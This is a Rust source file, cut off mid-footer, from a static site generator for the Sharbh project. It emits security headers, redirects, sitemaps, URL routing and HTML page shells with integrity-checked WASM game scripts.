use crate::cli::{BuildMode, SiteTarget};
use crate::diagrams::{render_ipc_topology_static_svg, render_ipc_topology_svg};
use crate::error::SiteError;
use crate::ingest::{
    DocPage, SUBTRACK_DEFS, SiteData, ToolRow, extract_gtm_summary, strip_front_matter,
};
use crate::learn::{
    PERSONA_TRACKS, render_drill, render_flagship_page, render_games_arcade, render_learn_hub,
    render_persona_track, render_play_hub,
};
use crate::markdown::{
    TocItem, brand_asset_dimensions, html_escape, render_markdown_doc_with_assets,
    sanitize_external_url,
};
use crate::nx;
use crate::theme::{ArcadeIntegrity, FlagshipAssets, IslandAssets, THEME_FAMILIES, icon};
use std::collections::BTreeMap;
use std::fs;
use std::path::Path;

const GH_PAGES_CSP: &str = "default-src 'none'; script-src 'none'; style-src 'self'; img-src 'self'; media-src 'none'; font-src 'self'; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none'";
const WEBSITE_HEADERS_BASE: &str = "/*\n  Content-Security-Policy: default-src 'none'; script-src 'none'; style-src 'self'; img-src 'self'; media-src 'none'; font-src 'self'; connect-src 'none'; frame-ancestors 'none'; form-action 'none'; base-uri 'none'; object-src 'none'\n  Cache-Control: no-cache, must-revalidate\n  X-Frame-Options: DENY\n  X-Content-Type-Options: nosniff\n  Referrer-Policy: strict-origin-when-cross-origin\n  Cross-Origin-Opener-Policy: same-origin\n  Strict-Transport-Security: max-age=31536000\n  Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=(), interest-cohort=(), browsing-topics=(), bluetooth=()\n\n/assets/*\n  ! Cache-Control\n  Cache-Control: public, max-age=300, must-revalidate\n\n/assets/fonts/*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/islands/*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/flagship/*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/site.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/nx.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/interactive.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/features.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/arcade.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/flagship.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/pitch.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/assets/studio.*\n  ! Cache-Control\n  Cache-Control: public, max-age=31536000, immutable\n\n/build-manifest.json\n  Cache-Control: no-cache, must-revalidate\n\n/install.sh\n  Cache-Control: no-cache, must-revalidate\n\n/install.ps1\n  Cache-Control: no-cache, must-revalidate\n";
const WEBSITE_HEADERS_PLAY_GAME_BLOCK: &str = "\n/learn/play/:game/*\n  ! Content-Security-Policy\n  Content-Security-Policy: default-src 'none'; script-src 'self' 'wasm-unsafe-eval'; style-src 'self'; img-src 'self'; font-src 'self'; connect-src 'self'; worker-src 'none'; frame-ancestors 'none'; form-action 'none'; base-uri 'none'; object-src 'none'\n";
const WEBSITE_REDIRECTS: &str = "/audit/* /tools/:splat 301\n/download /downloads/ 301\n/games /learn/play/ 301\n/games/* /learn/play/:splat 301\n/docs/features/matrix/ /matrix/ 301\n/docs/features/matrix /matrix/ 301\n/docs/guides/roadmap/ /roadmap/ 301\n/docs/guides/roadmap /roadmap/ 301\n/rscode /ide/ 301\n/rscode/ /ide/ 301\n/investors https://tantrh.com/investors/ 301\n/investors/* https://tantrh.com/investors/ 301\n";

const WEBSITE_HEADERS_REPLAY_BLOCK: &str = "\n/contain/replay/*\n  ! Content-Security-Policy\n  Content-Security-Policy: default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' blob:; font-src 'self'; connect-src 'none'; worker-src 'none'; frame-ancestors 'none'; form-action 'none'; base-uri 'none'; object-src 'none'\n";
const WEBSITE_HEADERS_ISLAND_BLOCK: &str = "\n/learn/studio/*\n  ! Content-Security-Policy\n  Content-Security-Policy: default-src 'none'; script-src 'self' 'wasm-unsafe-eval'; style-src 'self'; img-src 'self'; font-src 'self'; connect-src 'self'; worker-src 'none'; frame-ancestors 'none'; form-action 'none'; base-uri 'none'; object-src 'none'\n";

fn is_pre_ga(data: &SiteData) -> bool {
    data.release_manifest.is_none()
        || data
            .facts
            .narrative
            .as_ref()
            .and_then(|r| r.as_ref().ok())
            .is_some_and(|n| n.maturity.stage == "pre_ga")
}

fn gh_pages_mirror_canonical_path(route: &str) -> String {
    let normalized = if route.starts_with('/') {
        route.to_owned()
    } else {
        format!("/{route}")
    };
    if normalized == "/features/" {
        return "/features/".to_owned();
    }
    for prefix in [
        "/specs/",
        "/adr/",
        "/features/",
        "/research/",
        "/principles/",
        "/guides/",
    ] {
        if normalized.starts_with(prefix) {
            return format!("/docs{normalized}");
        }
    }
    if normalized == "/audit/" {
        return "/tools/".to_owned();
    }
    if let Some(rest) = normalized.strip_prefix("/audit/") {
        return format!("/tools/{rest}");
    }
    normalized
}

fn robots_meta(target: SiteTarget) -> &'static str {
    match target {
        SiteTarget::GhPages => "<meta name=\"robots\" content=\"noindex,follow\">\n",
        SiteTarget::Website => {
            "<meta name=\"robots\" content=\"index,follow,max-image-preview:large,max-snippet:-1\">\n"
        }
    }
}

fn canonical_url(target: SiteTarget, resolver: &UrlResolver, route: &str) -> String {
    if target == SiteTarget::GhPages {
        format!(
            "https://sharbh.dev{}",
            gh_pages_mirror_canonical_path(route)
        )
    } else {
        resolver.canonical(route)
    }
}

fn unix_secs_to_iso_date(secs: u64) -> String {
    let days = (secs / 86_400) as i64;
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1_460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = if m <= 2 { y + 1 } else { y };
    format!("{year:04}-{m:02}-{d:02}")
}

fn is_iso_date(s: &str) -> bool {
    let b = s.as_bytes();
    b.len() == 10
        && b[4] == b'-'
        && b[7] == b'-'
        && b[..4].iter().all(u8::is_ascii_digit)
        && b[5..7].iter().all(u8::is_ascii_digit)
        && b[8..10].iter().all(u8::is_ascii_digit)
}

fn latest_changelog_iso_date(changelog_md: &str) -> Option<String> {
    let mut best: Option<&str> = None;
    let bytes = changelog_md.as_bytes();
    if bytes.len() < 10 {
        return None;
    }
    for i in 0..=bytes.len() - 10 {
        if let Ok(slice) = std::str::from_utf8(&bytes[i..i + 10])
            && is_iso_date(slice)
            && best.is_none_or(|b| slice > b)
        {
            best = Some(slice);
        }
    }
    best.map(str::to_owned)
}

/// Deterministic O(1) sitemap `<lastmod>`: `SOURCE_DATE_EPOCH` -> `git show -s --format=%cs HEAD` -> latest `CHANGELOG.md` date.
fn resolve_sitemap_lastmod(repo_root: &Path, changelog_md: &str) -> Option<String> {
    if let Ok(raw) = std::env::var("SOURCE_DATE_EPOCH")
        && let Ok(secs) = raw.trim().parse::<u64>()
    {
        return Some(unix_secs_to_iso_date(secs));
    }
    let mut cmd = std::process::Command::new("git");
    cmd.args(["show", "-s", "--format=%cs", "HEAD"])
        .current_dir(repo_root);
    if let Ok(out) = crate::run_command_bounded(
        &mut cmd,
        None,
        std::time::Duration::from_secs(5),
        4096,
        4096,
    ) && out.status.success()
        && let Ok(text) = std::str::from_utf8(&out.stdout)
    {
        let trimmed = text.trim();
        if is_iso_date(trimmed) {
            return Some(trimmed.to_owned());
        }
    }
    latest_changelog_iso_date(changelog_md)
}

fn render_website_headers(
    allow_arcade: bool,
    allow_replay: bool,
    allow_island: bool,
    allow_flagship: bool,
) -> String {
    let mut out = WEBSITE_HEADERS_BASE.to_owned();
    if allow_arcade || allow_flagship {
        out.push_str(WEBSITE_HEADERS_PLAY_GAME_BLOCK);
    }
    if allow_replay {
        out.push_str(WEBSITE_HEADERS_REPLAY_BLOCK);
    }
    if allow_island {
        out.push_str(WEBSITE_HEADERS_ISLAND_BLOCK);
    }
    out
}

#[derive(Debug, Clone)]
pub struct UrlResolver {
    pub origin: String,
    pub base_path: String,
    pub asset_versions: BTreeMap<String, String>,
    pub css_files: BTreeMap<String, String>,
    pub arcade_integrity: Option<ArcadeIntegrity>,
    pub replay_sri: Option<String>,
    pub island_assets: Option<IslandAssets>,
    pub flagship_assets: Option<FlagshipAssets>,
}

impl UrlResolver {
    pub fn new(origin: &str, base_path: &str) -> Self {
        let clean_origin = origin.trim_end_matches('/').to_owned();
        let trimmed = base_path.trim().trim_matches('/');
        let clean_base = if trimmed.is_empty() {
            String::new()
        } else {
            format!("/{trimmed}")
        };
        Self {
            origin: clean_origin,
            base_path: clean_base,
            asset_versions: BTreeMap::new(),
            css_files: BTreeMap::new(),
            arcade_integrity: None,
            replay_sri: None,
            island_assets: None,
            flagship_assets: None,
        }
    }

    pub fn with_flagship_assets(mut self, assets: Option<FlagshipAssets>) -> Self {
        self.flagship_assets = assets;
        self
    }

    pub fn with_asset_versions(mut self, versions: BTreeMap<String, String>) -> Self {
        self.asset_versions = versions;
        self
    }

    pub fn with_css_files(mut self, css_files: BTreeMap<String, String>) -> Self {
        self.css_files = css_files;
        self
    }

    pub fn with_arcade_integrity(mut self, integrity: Option<ArcadeIntegrity>) -> Self {
        self.arcade_integrity = integrity;
        self
    }

    pub fn with_replay_sri(mut self, sri: Option<String>) -> Self {
        self.replay_sri = sri;
        self
    }

    pub fn with_island_assets(mut self, assets: Option<IslandAssets>) -> Self {
        self.island_assets = assets;
        self
    }

    pub fn href(&self, route: &str) -> String {
        if route.starts_with("http://") || route.starts_with("https://") {
            return route.to_owned();
        }
        let path = if route.starts_with('/') {
            route.to_owned()
        } else {
            format!("/{route}")
        };
        if self.base_path.is_empty() {
            path
        } else {
            format!("{}{}", self.base_path, path)
        }
    }

    pub fn canonical(&self, route: &str) -> String {
        format!("{}{}", self.origin, self.href(route))
    }

    pub fn asset(&self, rel: &str) -> String {
        let clean = rel.trim_start_matches('/');
        if let Some(hashed) = self.css_files.get(clean) {
            return self.href(&format!("/assets/{hashed}"));
        }
        let base = self.href(&format!("/assets/{clean}"));
        match self.asset_versions.get(clean) {
            Some(ver) => format!("{base}?v={ver}"),
            None => base,
        }
    }
}

#[derive(Debug, Clone)]
pub(crate) struct DocPrefix {
    pub(crate) guides: &'static str,
    principles: &'static str,
    pub(crate) specs: &'static str,
    adr: &'static str,
    pub(crate) features: &'static str,
    research: &'static str,
}

fn doc_prefix_for(target: SiteTarget) -> DocPrefix {
    match target {
        SiteTarget::Website => DocPrefix {
            guides: "/docs/guides",
            principles: "/docs/principles",
            specs: "/docs/specs",
            adr: "/docs/adr",
            features: "/docs/features",
            research: "/docs/research",
        },
        SiteTarget::GhPages => DocPrefix {
            guides: "/guides",
            principles: "/principles",
            specs: "/specs",
            adr: "/adr",
            features: "/features",
            research: "/research",
        },
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DossierLinkMode {
    GitHub,
    LocalAudit,
    LocalTools,
}

fn build_doc_route_map(
    data: &SiteData,
    target: SiteTarget,
    mode: BuildMode,
    p: &DocPrefix,
) -> BTreeMap<String, String> {
    let mut map = BTreeMap::new();
    for d in &data.principles_docs {
        map.insert(d.rel_path.clone(), format!("{}/{}/", p.principles, d.slug));
    }
    for d in &data.specs_docs {
        map.insert(d.rel_path.clone(), format!("{}/{}/", p.specs, d.slug));
    }
    for d in &data.adr_docs {
        map.insert(d.rel_path.clone(), format!("{}/{}/", p.adr, d.slug));
    }
    for d in &data.feature_docs {
        map.insert(d.rel_path.clone(), format!("{}/{}/", p.features, d.slug));
    }
    for d in &data.research_briefs {
        map.insert(d.rel_path.clone(), format!("{}/{}/", p.research, d.slug));
    }
    for d in &data.guide_docs {
        map.insert(d.rel_path.clone(), format!("{}/{}/", p.guides, d.slug));
    }
    map.insert(
        "principles/README.md".to_owned(),
        format!("{}/", p.principles),
    );
    map.insert("specs/README.md".to_owned(), format!("{}/", p.specs));
    map.insert("adr/README.md".to_owned(), format!("{}/", p.adr));
    map.insert("features/README.md".to_owned(), format!("{}/", p.features));
    map.insert("research/README.md".to_owned(), format!("{}/", p.research));
    map.insert("journeys/README.md".to_owned(), "/journeys/".to_owned());
    if target == SiteTarget::Website {
        map.insert("features/matrix.md".to_owned(), "/matrix/".to_owned());
        map.insert("design/roadmap.md".to_owned(), "/roadmap/".to_owned());
        map.insert("learn/README.md".to_owned(), "/learn/".to_owned());
        map.insert("learn/katas.yaml".to_owned(), "/learn/katas/".to_owned());
        for (slug, doc) in &data.learn_handbooks {
            map.insert(doc.rel_path.clone(), format!("/learn/{slug}/"));
        }
    } else {
        map.insert("learn/katas.yaml".to_owned(), "/learn/katas/".to_owned());
        for (slug, doc) in &data.learn_handbooks {
            if slug == "troubleshooting" || slug.starts_with("cookbook-") {
                map.insert(doc.rel_path.clone(), format!("/learn/{slug}/"));
            }
        }
    }
    if target == SiteTarget::Website && mode == BuildMode::Full {
        for tool in &data.tools {
            map.insert(tool.dossier_path.clone(), format!("/tools/{}/", tool.slug));
        }
    }
    if target == SiteTarget::GhPages && mode == BuildMode::Full {
        for tool in &data.tools {
            map.insert(tool.dossier_path.clone(), format!("/audit/{}/", tool.slug));
        }
    }
    map
}

pub fn emit_site(
    data: &SiteData,
    target: SiteTarget,
    mode: BuildMode,
    resolver: &UrlResolver,
    git_sha: &str,
    out_dir: &Path,
) -> Result<usize, SiteError> {
    let mut pages: BTreeMap<String, String> = BTreeMap::new();
    let mut static_files: BTreeMap<String, String> = BTreeMap::new();

    match target {
        SiteTarget::GhPages => {
            static_files.insert(".nojekyll".to_owned(), String::new());
            build_gh_pages(data, mode, resolver, git_sha, &mut pages, &mut static_files)?;
        }
        SiteTarget::Website => {
            let headers = render_website_headers(
                resolver.arcade_integrity.is_some(),
                resolver.replay_sri.is_some(),
                resolver.island_assets.is_some(),
                resolver.flagship_assets.is_some(),
            );
            static_files.insert("_headers".to_owned(), headers);
            static_files.insert("_redirects".to_owned(), WEBSITE_REDIRECTS.to_owned());
            build_website(data, mode, resolver, git_sha, &mut pages, &mut static_files)?;
        }
    }

    for route in pages.keys() {
        if route == "/r" || route == "/r/" || route.starts_with("/r/") {
            return Err(SiteError::SecurityViolation(format!(
                "Route '{route}' is reserved for app.sharbh.dev and banned on {}.",
                target.as_str()
            )));
        }
    }

    let mut sitemap_urls: Vec<String> = Vec::new();
    for (route, html) in &pages {
        if route == "/404.html" {
            fs::write(out_dir.join("404.html"), html)?;
            continue;
        }
        let rel_dir = route.trim_matches('/');
        let dir = if rel_dir.is_empty() {
            out_dir.to_path_buf()
        } else {
            out_dir.join(rel_dir)
        };
        fs::create_dir_all(&dir)?;
        fs::write(dir.join("index.html"), html)?;
        sitemap_urls.push(resolver.canonical(route));
    }

    sitemap_urls.sort();
    let lastmod = resolve_sitemap_lastmod(&data.repo_root, &data.changelog_md);
    let mut sitemap = String::from(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<urlset xmlns=\"http://www.sitemaps.org/schemas/sitemap/0.9\">\n",
    );
    for u in &sitemap_urls {
        if let Some(ref lm) = lastmod {
            sitemap.push_str(&format!(
                "  <url><loc>{}</loc><lastmod>{lm}</lastmod></url>\n",
                html_escape(u)
            ));
        } else {
            sitemap.push_str(&format!("  <url><loc>{}</loc></url>\n", html_escape(u)));
        }
    }
    sitemap.push_str("</urlset>\n");
    static_files.insert("sitemap.xml".to_owned(), sitemap);
    let robots_txt = match target {
        SiteTarget::Website => format!(
            "User-agent: *\nAllow: /\nSitemap: {}\n",
            resolver.canonical("/sitemap.xml")
        ),
        SiteTarget::GhPages => "User-agent: *\nAllow: /\n".to_owned(),
    };
    static_files.insert("robots.txt".to_owned(), robots_txt);

    for (rel, content) in &static_files {
        let dest = out_dir.join(rel);
        if let Some(parent) = dest.parent() {
            fs::create_dir_all(parent)?;
        }
        fs::write(&dest, content)?;
    }

    Ok(pages.len())
}

fn theme_color_meta(data: &SiteData) -> String {
    let tokens = data.facts.tokens.as_ref().and_then(|r| r.as_ref().ok());
    let dark = tokens
        .and_then(|bt| bt.themes.get("sharbh-dark"))
        .and_then(|t| t.chrome.get("bg_canvas"))
        .map(|c| c.rgb.to_hex())
        .unwrap_or_else(|| "#180C10".to_owned());
    let light = tokens
        .and_then(|bt| bt.themes.get("sharbh-light"))
        .and_then(|t| t.chrome.get("bg_canvas"))
        .map(|c| c.rgb.to_hex())
        .unwrap_or_else(|| "#FFF3F7".to_owned());
    format!(
        "<meta name=\"color-scheme\" content=\"light dark\">\n\
<meta name=\"theme-color\" media=\"(prefers-color-scheme: dark)\" content=\"{}\">\n\
<meta name=\"theme-color\" media=\"(prefers-color-scheme: light)\" content=\"{}\">\n",
        html_escape(&dark),
        html_escape(&light),
    )
}

struct ShellCtx<'a> {
    target: SiteTarget,
    resolver: &'a UrlResolver,
    data: &'a SiteData,
    git_sha: &'a str,
}

#[derive(Default)]
struct ShellMeta<'a> {
    og_title: Option<&'a str>,
    og_description: Option<&'a str>,
    og_image: Option<&'a str>,
    extra_head: Option<&'a str>,
    compact_footer: bool,
}

fn page_shell(
    ctx: &ShellCtx<'_>,
    route: &str,
    title: &str,
    description: &str,
    body_html: &str,
) -> String {
    page_shell_with_meta(
        ctx,
        route,
        title,
        description,
        body_html,
        ShellMeta::default(),
    )
}

fn page_shell_with_meta(
    ctx: &ShellCtx<'_>,
    route: &str,
    title: &str,
    description: &str,
    body_html: &str,
    meta: ShellMeta<'_>,
) -> String {
    let ShellCtx {
        target,
        resolver,
        data,
        git_sha,
    } = *ctx;
    let p = doc_prefix_for(target);
    let base_body_cls = match target {
        SiteTarget::Website => "surface-flagship",
        SiteTarget::GhPages => "surface-telemetry",
    };
    let is_dense_route = [
        "/docs/",
        "/tools/",
        "/crates/",
        "/waves/",
        "/gates/",
        "/reference/",
        "/matrix/",
    ]
    .iter()
    .any(|prefix| route.starts_with(prefix));
    let body_cls = if is_dense_route {
        format!("{base_body_cls} surface-dense")
    } else {
        base_body_cls.to_owned()
    };
    let nav_items: &[(&str, &str)] = match target {
        SiteTarget::Website => &[
            ("/features/", "Features"),
            ("/docs/", "Docs"),
            ("/tools/", "Tools"),
            ("/docs/specs/", "Specs"),
            ("/learn/", "Learn"),
        ],
        SiteTarget::GhPages => &[
            ("/docs/", "Docs"),
            ("/specs/", "Specs"),
            ("/adr/", "ADRs"),
            ("/features/", "Features"),
            ("/research/", "Research"),
            ("/audit/", "Audit"),
        ],
    };

    let mut nav_links = String::new();
    let mut mobile_links = String::new();
    for (path, label) in nav_items {
        let current = if route == *path || (path != &"/" && route.starts_with(path)) {
            " aria-current=\"page\""
        } else {
            ""
        };
        let url = html_escape(&resolver.href(path));
        nav_links.push_str(&format!("<a href=\"{url}\"{current}>{label}</a>"));
        mobile_links.push_str(&format!("<a href=\"{url}\"{current}>{label}</a>"));
    }
    mobile_links.push_str(
        "<a href=\"https://github.com/Tantrh/sharbh\" rel=\"noopener noreferrer\" target=\"_blank\">GitHub</a>",
    );

    let csp_meta = if target == SiteTarget::GhPages {
        format!(
            "<meta http-equiv=\"Content-Security-Policy\" content=\"{GH_PAGES_CSP}\">\n{}",
            robots_meta(target)
        )
    } else {
        robots_meta(target).to_owned()
    };
    let studio_css_link =
        if route == "/features/" && resolver.css_files.contains_key("features.css") {
            format!(
                "<link rel=\"stylesheet\" href=\"{}\">\n",
                html_escape(&resolver.asset("features.css"))
            )
        } else if matches!(route, "/brand/" | "/learn/studio/" | "/fonts/") {
            let mut s = format!(
                "<link rel=\"stylesheet\" href=\"{}\">\n",
                html_escape(&resolver.asset("studio.css"))
            );
            if route == "/learn/studio/" {
                use std::fmt::Write;
                let _ = writeln!(
                    s,
                    "<link rel=\"stylesheet\" href=\"{}\">",
                    html_escape(&resolver.asset("interactive.css"))
                );
            }
            s
        } else {
            String::new()
        };
    let arcade_game_id = match route {
        "/learn/play/cedar/" => Some(1u32),
        "/learn/play/undo/" => Some(2u32),
        "/learn/play/tokens/" => Some(3u32),
        "/learn/play/lattice/" => Some(4u32),
        "/learn/play/swarm/" => Some(5u32),
        "/learn/play/voice/" => Some(6u32),
        _ => None,
    };
    let (arcade_css_link, arcade_script_tag) = if target == SiteTarget::Website
        && let Some(game_id) = arcade_game_id
        && let Some(sri) = resolver.arcade_integrity.as_ref()
    {
        (
            format!(
                "<link rel=\"stylesheet\" href=\"{}\">\n",
                html_escape(&resolver.asset("arcade.css"))
            ),
            format!(
                "<script type=\"module\" src=\"{}\" integrity=\"{}\" crossorigin=\"anonymous\" data-game-id=\"{game_id}\" data-wasm-url=\"{}\" data-wasm-integrity=\"{}\"></script>\n",
                html_escape(&resolver.asset("arcade/boot.js")),
                html_escape(&sri.boot_js_sri),
                html_escape(&resolver.asset("arcade/srx_arcade.wasm")),
                html_escape(&sri.wasm_sri),
            ),
        )
    } else {
        (String::new(), String::new())
    };
    let flagship_game_id = match route {
        "/learn/play/metro/" => Some(1u32),
        "/learn/play/vault/" => Some(2u32),
        "/learn/play/breaker/" => Some(3u32),
        "/learn/play/bastion/" => Some(4u32),
        "/learn/play/pinball/" => Some(5u32),
        "/learn/play/drift/" => Some(6u32),
        "/learn/play/vanguard/" => Some(7u32),
        "/learn/play/green/" => Some(8u32),
        "/learn/play/billiards/" => Some(9u32),
        "/learn/play/bowling/" => Some(10u32),
        "/learn/play/hockey/" => Some(11u32),
        "/learn/play/stack/" => Some(12u32),
        "/learn/play/maze/" => Some(13u32),
        "/learn/play/cycle/" => Some(14u32),
        "/learn/play/roll/" => Some(15u32),
        "/learn/play/cross/" => Some(16u32),
        "/learn/play/tank/" => Some(17u32),
        "/learn/play/hop/" => Some(18u32),
        "/learn/play/invade/" => Some(19u32),
        "/learn/play/bomber/" => Some(20u32),
        "/learn/play/meteor/" => Some(21u32),
        "/learn/play/missile/" => Some(22u32),
        "/learn/play/lander/" => Some(23u32),
        "/learn/play/viper/" => Some(24u32),
        "/learn/play/vortex/" => Some(25u32),
        "/learn/play/dig/" => Some(26u32),
        "/learn/play/defend/" => Some(27u32),
        "/learn/play/joust/" => Some(28u32),
        "/learn/play/climb/" => Some(29u32),
        "/learn/play/blitz/" => Some(30u32),
        "/learn/play/slice/" => Some(31u32),
        "/learn/play/burst/" => Some(32u32),
        "/learn/play/dash/" => Some(33u32),
        "/learn/play/slide/" => Some(34u32),
        "/learn/play/vial/" => Some(35u32),
        "/learn/play/raid/" => Some(36u32),
        "/learn/play/lode/" => Some(37u32),
        "/learn/play/rover/" => Some(38u32),
        "/learn/play/heli/" => Some(39u32),
        "/learn/play/lift/" => Some(40u32),
        "/learn/play/dive/" => Some(41u32),
        "/learn/play/dome/" => Some(42u32),
        "/learn/play/fort/" => Some(43u32),
        "/learn/play/disc/" => Some(44u32),
        "/learn/play/chef/" => Some(45u32),
        "/learn/play/serve/" => Some(46u32),
        "/learn/play/rally/" => Some(47u32),
        "/learn/play/pipe/" => Some(48u32),
        "/learn/play/sweep/" => Some(49u32),
        "/learn/play/push/" => Some(50u32),
        "/learn/play/flip/" => Some(51u32),
        "/learn/play/lock/" => Some(52u32),
        "/learn/play/beam/" => Some(53u32),
        "/learn/play/sort/" => Some(54u32),
        "/learn/play/peg/" => Some(55u32),
        "/learn/play/pair/" => Some(56u32),
        _ => None,
    };
    let (flagship_css_link, flagship_script_tag) = if target == SiteTarget::Website
        && let Some(game_id) = flagship_game_id
        && let Some(fl) = resolver.flagship_assets.as_ref()
    {
        (
            format!(
                "<link rel=\"stylesheet\" href=\"{}\">\n",
                html_escape(&resolver.asset("flagship.css"))
            ),
            format!(
                "<script type=\"module\" src=\"{}\" integrity=\"{}\" crossorigin=\"anonymous\" data-game-id=\"{game_id}\" data-wasm=\"{}\" data-wasm-sri=\"{}\"></script>\n",
                html_escape(&resolver.asset(&fl.boot_rel)),
                html_escape(&fl.boot_sri),
                html_escape(&resolver.asset(&fl.wasm_rel)),
                html_escape(&fl.wasm_sri),
            ),
        )
    } else {
        (String::new(), String::new())
    };
    let island_script_tag = if target == SiteTarget::Website
        && route == "/learn/studio/"
        && let Some(isl) = resolver.island_assets.as_ref()
    {
        format!(
            "<script type=\"module\" src=\"{}\" integrity=\"{}\" crossorigin=\"anonymous\" data-island=\"studio\" data-wasm-url=\"{}\" data-wasm-integrity=\"{}\"></script>\n",
            html_escape(&resolver.asset(&isl.boot_rel)),
            html_escape(&isl.boot_sri),
            html_escape(&resolver.asset(&isl.wasm_rel)),
            html_escape(&isl.wasm_sri),
        )
    } else {
        String::new()
    };
    let footer_mode_note = if target == SiteTarget::Website
        && arcade_game_id.is_some()
        && resolver.arcade_integrity.is_some()
    {
        "WebGL2 WASM &middot; SHA-256 SRI"
    } else if target == SiteTarget::Website
        && route == "/learn/studio/"
        && resolver.island_assets.is_some()
    {
        "Rust-WASM &middot; 0 Hz Idle &middot; SHA-256 SRI"
    } else {
        "0 B JS &middot; 0 B telemetry &middot; 0 B third-party JS"
    };
    let page_title = if title == "Sharbh" {
        let fallback = "Run agents locally. Keep secrets contained.";
        let h = ctx
            .data
            .facts
            .narrative
            .as_ref()
            .and_then(|r| r.as_ref().ok())
            .map(|n| n.positioning.headline.as_str())
            .unwrap_or(fallback);
        format!("Sharbh: {h}")
    } else {
        format!("{title} — Sharbh")
    };
    let short_sha: String = git_sha.chars().take(7).collect();
    let canonical = canonical_url(target, resolver, route);

    let footer_tools = match target {
        SiteTarget::Website => resolver.href("/tools/"),
        SiteTarget::GhPages => resolver.href("/audit/"),
    };
    let footer_matrix = match target {
        SiteTarget::Website => resolver.href("/matrix/"),
        SiteTarget::GhPages => resolver.href(&format!("{}/matrix/", p.features)),
    };
    let footer_roadmap = match target {
        SiteTarget::Website => resolver.href("/roadmap/"),
        SiteTarget::GhPages => resolver.href(&format!("{}/roadmap/", p.guides)),
    };
    let footer_learn = match target {
        SiteTarget::Website => resolver.href("/learn/"),
        SiteTarget::GhPages => resolver.href("/games/"),
    };
    let footer_contain = html_escape(&resolver.href("/contain/"));
    let footer_showcase = html_escape(&resolver.href("/showcase/"));
    let footer_replay_li = if target == SiteTarget::Website && resolver.replay_sri.is_some() {
        format!(
            "<li><a href=\"{}\">Offline Receipt Verifier</a></li>",
            html_escape(&resolver.href("/contain/replay/"))
        )
    } else {
        String::new()
    };
    let footer_brand = match target {
        SiteTarget::Website => resolver.href("/brand/"),
        SiteTarget::GhPages => resolver.href(&format!("{}/design-system/", p.guides)),
    };
    let footer_downloads = match target {
        SiteTarget::Website => resolver.href("/downloads/"),
        SiteTarget::GhPages => "https://github.com/Tantrh/sharbh/releases".to_owned(),
    };
    let footer_benchmarks_li = match target {
        SiteTarget::Website => format!(
            "<li><a href=\"{}\">Benchmarks</a></li>\n<li><a href=\"{}\">Zed &amp; Delta Parity</a></li>",
            html_escape(&resolver.href("/benchmarks/")),
            html_escape(&resolver.href("/zed/")),
        ),
        SiteTarget::GhPages => String::new(),
    };
    let footer_studio_li = match target {
        SiteTarget::Website => format!(
            "<li><a href=\"{}\">Developer Proof Studio</a></li>",
            html_escape(&resolver.href("/learn/studio/"))
        ),
        SiteTarget::GhPages => String::new(),
    };
    let footer_labs_li = match target {
        SiteTarget::Website => format!(
            "<li><a href=\"{}\">Sharbh Labs</a></li>",
            html_escape(&resolver.href("/labs/"))
        ),
        SiteTarget::GhPages => String::new(),
    };
    let footer_investors_li = "<li><a href=\"https://tantrh.com/investors/\" rel=\"noopener noreferrer\" target=\"_blank\">Investors</a></li>";
    let footer_html = if meta.compact_footer {
        let index_href = match target {
            SiteTarget::Website => ("/tools/", "Tool Explorer"),
            SiteTarget::GhPages => ("/audit/", "Audit Index"),
        };
        format!(
            "<footer class=\"site-footer\"><div class=\"footer-bottom\"><div class=\"footer-inner\">\
<span><strong>SHARBH</strong> v{} &middot; <code>{}</code> &middot; Apache-2.0 License</span>\
<span class=\"nowrap\"><a href=\"{}\">{}</a> &middot; <a href=\"{}\">Docs</a> &middot; <a href=\"https://sharbh.dev/\">sharbh.dev</a> &middot; <a href=\"https://prangri.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Prangri</a> &middot; <a href=\"https://shulni.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Shulni</a> &middot; <a href=\"https://mandrh.dev/\" rel=\"noopener noreferrer\" target=\"_blank\">Mandrh</a></span>\
</div></div></footer>\n",
            html_escape(&data.facts.version),
            html_escape(&short_sha),
            html_escape(&resolver.href(index_href.0)),
            index_href.1,
            html_escape(&resolver.href("/docs/")),
        )
    } else {
        format!(
            "<footer class=\"site-footer\">\
<div class=\"footer-cols\">\
<div class=\"footer-col\"><h2>Platform</h2><ul>\
<li><a href=\"{}\">Overview</a></li>\
<li><a href=\"{}\">Docs Hub</a></li>\
<li><a href=\"{footer_tools}\">Tool Explorer</a></li>\
<li><a href=\"{footer_matrix}\">Cross-ADE Matrix</a></li>\
</ul></div>\
<div class=\"footer-col\"><h2>Specifications</h2><ul>\
<li><a href=\"{}\">Crate Specs</a></li>\
<li><a href=\"{}\">Accepted ADRs</a></li>\
<li><a href=\"{}\">Feature Specs</a></li>\
<li><a href=\"{}\">Research Briefs</a></li>\
<li><a href=\"{}\">AGENTS.md</a></li>\
</ul></div>\
<div class=\"footer-col\"><h2>Explore</h2><ul>\
<li><a href=\"{footer_contain}\">Attack vs. Contain</a></li>\
{footer_replay_li}\
{footer_studio_li}\
